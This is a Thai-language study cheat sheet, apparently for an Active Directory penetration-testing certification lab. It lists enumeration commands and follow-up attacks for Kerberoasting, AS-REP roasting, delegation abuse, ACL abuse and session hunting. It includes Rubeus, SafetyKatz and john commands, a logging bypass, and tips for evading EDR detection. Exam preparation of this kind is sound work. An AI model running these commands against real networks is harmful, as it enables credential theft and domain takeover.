## ⚙️ Setup ก่อนเริ่ม (ทำทุกครั้ง)

```powershell
C:\AD\Tools\InviShell\RunWithRegistryNonAdmin.bat
. C:\AD\Tools\PowerView.ps1
```

> **ทำไมต้องทำ:** Invisi-Shell = ใส่ถุงมือไม่ให้ทิ้งลายนิ้วมือ (bypass logging) ทำก่อนโหลด PowerView เสมอ

---

## 📋 ตารางรวมท่าเช็คทั้งหมด

| #   | Attack Path                                          | คำสั่งเช็ค (PowerView)                                                                            | คำสั่งเช็ค (AD Module)                                        | เปรียบเทียบ                                                                            |
| --- | ---------------------------------------------------- | ------------------------------------------------------------------------------------------------- | ------------------------------------------------------------- | -------------------------------------------------------------------------------------- |
| 1   | **[[Kerberoasting]]**                                | `Get-DomainUser -SPN`                                                                             | `Get-ADUser -Filter {ServicePrincipalName -ne "$null"}`       | หา user ที่ "แขวนป้ายบริการ" (SPN) — ใครมีป้ายแขวนคือขอตั๋วมา crack offline ได้        |
| 2   | **[[AS-REP Roasting]]**                              | `Get-DomainUser -PreauthNotRequired -Verbose`                                                     | `Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True}`        | หา user ที่ "ลืมล็อคประตู" (ปิด preauth) — ขอตั๋วมา crack ได้โดยไม่ต้องมี credential   |
| 3   | **[[Unconstrained Delegation]]**                     | `Get-DomainComputer -UnConstrained`                                                               | `Get-ADComputer -Filter {TrustedForDelegation -eq $True}`     | หาเครื่องที่เป็น "ตู้เซฟไม่มีกุญแจ" — ใครแวะมาเสียบตั๋ว (TGT) จะถูกขโมยเก็บไว้ทันที    |
| 4   | **[[Constrained Delegation]] (user)**                | `Get-DomainUser -TrustedToAuth`                                                                   | `Get-ADObject -Filter {msDS-AllowedToDelegateTo -ne "$null"}` | หา user ที่ได้ "ใบอนุญาตปลอมตัว" ไปยังบริการที่กำหนดไว้เท่านั้น                        |
| 5   | **[[Constrained Delegation]] (computer)**            | `Get-DomainComputer -TrustedToAuth`                                                               | `Get-ADObject -Filter {msDS-AllowedToDelegateTo -ne "$null"}` | เหมือนข้อ 4 แต่เป็นระดับเครื่อง (machine account)                                      |
| 6   | **[[Resource-Based Constrained Delegation (RBCD)]]** | `Find-InterestingDomainAcl` (หา Write บน object ที่มี `msDS-AllowedToActOnBehalfOfOtherIdentity`) | ดู attribute `PrincipalsAllowedToDelegateToAccount`           | หา "กุญแจสำรอง" (Write permission) ของห้องที่เจ้าของอนุญาตให้คนอื่นปลอมตัวเข้ามาได้    |
| 7   | **ACL Abuse**                                        | `Find-InterestingDomainAcl -ResolveGUIDs`                                                         | —                                                             | สแกนหา "ประตูที่ไม่ได้ล็อค" ทั่วบ้าน — ใครมีสิทธิ์พิเศษเหนือ object ไหนบ้างที่ไม่ควรมี |
| 8   | **Session Hunting**                                  | `Find-DomainUserLocation`, `Invoke-SessionHunter`                                                 | —                                                             | ตามหาว่า "ผู้จัดการใหญ่" (Domain Admin) ไปนั่งห้องไหน                                  |
| 9   | **GPO Abuse**                                        | `Get-DomainGPO`, `Get-DomainOU`                                                                   | `Get-GPO -All`                                                | เช็คว่า GPO ไหนที่เราแก้ไขได้ — ใบสั่งงานกลางที่ส่งไปทุกเครื่อง แอบแก้ได้ไหม           |

---

## 🔍 รายละเอียดแต่ละท่า — "เจอแล้วทำอะไรต่อ"

### 1️⃣ Kerberoasting

```powershell
# เช็ค
Get-DomainUser -SPN | select samaccountname,serviceprincipalname

# เจอแล้ว → ขอ TGS มา crack
Rubeus.exe kerberoast /outfile:hashes.txt /rc4opsec
john.exe --wordlist=10k-worst-pass.txt hashes.txt
```

> **ทำไมใช้ `/rc4opsec`:** เลี่ยงการโดนจับ downgrade encryption จาก MDI/EDR เหมือนเดินเข้าประตูที่ไม่มีกล้อง แทนประตูที่จับได้ทุกครั้งที่มีคน downgrade การเข้ารหัส

---

### 2️⃣ AS-REP Roasting

```powershell
# เช็ค
Get-DomainUser -PreauthNotRequired -Verbose

# เจอแล้ว → ขอ AS-REP มา crack (ไม่ต้องมี credential เลย!)
Rubeus.exe asreproast /user:VPN1user /outfile:asrephashes.txt
john.exe --wordlist=10k-worst-pass.txt asrephashes.txt
```

> **จุดเด่น:** ท่านี้พิเศษสุดเพราะ **ไม่ต้องมี credential ใดๆ เลย** ก็ยิงได้ เหมือนเจอบ้านที่ไม่มีคนอยู่ ประตูเปิดทิ้งไว้ เดินเข้าไปหยิบของได้เลย

---

### 3️⃣ Unconstrained Delegation

```powershell
# เช็ค
Get-DomainComputer -UnConstrained

# เจอแล้ว → compromise เครื่องนั้นก่อน แล้วรอ/หลอก DA ให้ connect เข้ามา
# เร่งได้ด้วย Printer Bug (SpoolSample) บังคับ DC ต่อเข้ามา
SafetyKatz.exe "sekurlsa::tickets /export"
```

> เหมือนแอบซ่อนกล้องในตู้เซฟ รอให้เจ้าของมาเปิดตู้ครั้งหนึ่ง กุญแจสำรอง (TGT) จะถูกถ่ายเก็บไว้อัตโนมัติ

---

### 4️⃣–5️⃣ Constrained Delegation

```powershell
# เช็ค user
Get-DomainUser -TrustedToAuth

# เช็ค computer
Get-DomainComputer -TrustedToAuth

# เจอแล้ว → ต้องมี credential ของ account นั้นก่อน แล้วใช้ S4U ปลอมตัว
Rubeus.exe s4u /user:websvc /aes256:<hash> /impersonateuser:Administrator /msdsspn:CIFS/dcorp-mssql /ptt
```

> ต่างจาก Unconstrained ตรงที่ "ใบอนุญาตปลอมตัว" ใช้ได้แค่บริการที่ระบุไว้ (`msDS-AllowedToDelegateTo`) — เหมือนบัตรผ่านที่เขียนชัดว่าเข้าได้แค่ห้องไหน

---

### 6️⃣ RBCD (Resource-Based Constrained Delegation)

```powershell
# เช็คว่าเรามี Write permission บน object ไหนบ้าง
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "studentx"}
```

**เงื่อนไข 2 อย่างต้องมีครบ:**

1. มี **Write permission** เหนือ object เป้าหมาย (ตั้งค่า `msDS-AllowedToActOnBehalfOfOtherIdentity`)
2. มี **object ที่มี SPN** ในมือ (เช่น เครื่องที่ join domain ได้เอง — default quota คือ 10 เครื่อง/user)

> เหมือนต้องมี **กุญแจสำรอง** (Write permission) + **ตัวปลอมตัว** (SPN object) พร้อมกัน ถึงจะเดินเข้าไปแทนตัวจริงได้

---

### 7️⃣ ACL Abuse (ท่าที่ครอบคลุมสุด)

```powershell
Find-InterestingDomainAcl -ResolveGUIDs
```

> นี่คือท่า **"ตรวจทั้งบ้านรวดเดียว"** — เจอ GenericAll / GenericWrite / WriteDACL / WriteOwner / ForceChangePassword ที่ user เรามีสิทธิ์เหนือ object อื่น ดู **ACL_Mindmap** เพื่อ map ว่าสิทธิ์แต่ละแบบต่อยอดเป็นอะไรได้บ้าง

---

### 8️⃣ [[Session Hunting Checklist]]

ดูรายละเอียดเต็มในตารางท่าเช็ค session (ด้านล่าง)

---


### กฎการเลือกท่าแบบเร็ว

```
ยังไม่มี Local Admin ที่ไหนเลย?
├── ใช่ → ใช้ Invoke-SessionHunter หรือ Get-LoggedonLocal
│         (พึ่ง Remote Registry อย่างเดียว ไม่ง้อ admin)
│
└── ไม่ใช่ (มี admin อย่างน้อย 1 เครื่องแล้ว)
    ├── อยากรู้ real-time SMB session → Get-NetSession
    ├── อยากรู้ใคร active login อยู่ → Get-NetLoggedon
    ├── อยากรู้ user คนล่าสุดที่เคย login → Get-LastLoggedOn
    └── อยากได้ภาพรวมทั้งโดเมนรวดเดียว → Find-DomainUserLocation
```

---

## ✅ Checklist ฉบับเต็ม — ลำดับที่ใช้ในห้องสอบ

```
[ ] STEP 0: Setup
    RunWithRegistryNonAdmin.bat → . PowerView.ps1

[ ] STEP 1: Baseline Enumeration
    Get-DomainUser | Get-DomainComputer | Get-DomainGroupMember "Domain Admins"

[ ] STEP 2: Low-hanging fruit ก่อน (ไม่ต้องมี credential พิเศษ)
    ├─ Get-DomainUser -PreauthNotRequired -Verbose   (AS-REP Roast)
    └─ Get-DomainUser -SPN                            (Kerberoast)

[ ] STEP 3: เช็ค Delegation ทุกแบบ
    ├─ Get-DomainComputer -UnConstrained
    ├─ Get-DomainUser -TrustedToAuth
    └─ Get-DomainComputer -TrustedToAuth

[ ] STEP 4: เช็ค ACL (ท่ากว้างสุด ครอบคลุมสุด)
    Find-InterestingDomainAcl -ResolveGUIDs

[ ] STEP 5: เช็ค RBCD (ต้องมีผล STEP 4 ก่อน)
    ดู Write permission จาก STEP 4 + เช็คว่ามี machine account ของเราไหม

[ ] STEP 6: Session Hunting (หา DA อยู่เครื่องไหน)
    Invoke-SessionHunter หรือ Find-DomainUserLocation

[ ] STEP 7: ได้ credential/access ใหม่ → กลับไป STEP 1-6 วนใหม่
    (นี่คือหัวใจของ Attack Path — ทำวนไปจนถึง Domain Admin)
```

---

## 📖 ตาราง "เจอแล้วทำอะไรต่อ" (Session Hunting)

|UserSession ตรงกับ Domain Admin?|Access = True?|ทำอะไรต่อ|
|---|---|---|
|✅ ใช่|✅ ใช่|🎯 เจอทองคำ! dump credential ได้ทันที|
|✅ ใช่|❌ ไม่ / ว่าง|🔓 ต้องหาทาง privesc เข้าเครื่องนั้นก่อน|
|❌ ไม่ใช่ Domain Admin|-|ข้ามไปเครื่องถัดไป|

---

## 💡 เทคนิคช่วยสอบให้ไว

1. **AS-REP + Kerberoast ก่อนเสมอ** เพราะไม่ต้องมีสิทธิ์พิเศษอะไรเลย แค่เป็น domain user ธรรมดาก็ยิงได้ — เช็คลิ้นชักที่ไม่ได้ล็อคก่อนเสมอ ก่อนจะไปงัดตู้เซฟ
    
2. **`Find-InterestingDomainAcl` ควรรันแทบทุกครั้งที่ได้ user ใหม่** เพราะครอบคลุมหลาย attack (RBCD, GenericAll, ForceChangePassword ฯลฯ) ในคำสั่งเดียว — คุ้มเวลาสุด
    
3. **Delegation checks** ทำทีเดียวจบได้ เพราะเป็น static configuration ไม่เปลี่ยนบ่อย
    
4. **Session Hunting ควรทำวนซ้ำเป็นระยะ** ระหว่างทำ step อื่น เพราะ session เปลี่ยนตลอดเวลา
    
5. **เขียน `servers.txt` ไว้ใช้ซ้ำ** ทุกครั้งที่หา session ใหม่ ไม่ต้อง `Get-DomainComputer` ใหม่ทุกรอบ — ตัด DC ออกเพื่อ OPSEC ที่ดีกว่า
    
6. **ตั้ง alias สั้นๆ ไว้ล่วงหน้า** ก่อนเริ่มสอบ จะได้ไม่ต้องพิมพ์ path ยาวๆ ทุกครั้ง